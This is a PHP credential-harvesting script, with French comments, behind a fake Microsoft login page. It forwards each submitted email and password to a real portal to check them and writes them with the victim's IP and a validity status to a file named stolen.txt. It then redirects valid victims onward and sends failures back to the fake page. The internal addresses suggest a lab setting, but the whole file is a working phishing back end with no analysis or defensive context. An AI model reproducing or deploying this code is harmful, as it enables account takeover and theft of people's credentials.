<?php
$email    = strtolower(trim($_POST['email'] ?? ''));
$password = trim($_POST['password'] ?? '');
$ip       = $_SERVER['REMOTE_ADDR'];
$date     = date('Y-m-d H:i:s');

// Vérifier sur le VRAI portail (Web Server port 80)
$ch = curl_init('http://192.168.142.10/login_check.php');
curl_setopt($ch, CURLOPT_POST, true);
curl_setopt($ch, CURLOPT_POSTFIELDS, http_build_query([
    'email'    => $email,
    'password' => $password
]));
curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
curl_setopt($ch, CURLOPT_TIMEOUT, 5);
$response = curl_exec($ch);
curl_close($ch);

$result = json_decode($response, true);
$status = ($result && $result['status'] === 'OK') ? 'CORRECT' : 'FAUX';

// Enregistrer dans stolen.txt
file_put_contents(
    '/var/www/html/stolen.txt',
    "[$date] IP:$ip | user:$email | pass:$password | STATUS:$status\n",
    FILE_APPEND
);

// Rediriger
if ($status === 'CORRECT') {
    header("Location: http://100.84.29.124/dashboard.html");
} else {
    header("Location: http://100.84.29.124:8080/microsoft_login_fake.html?error=1");
}
exit;
?>
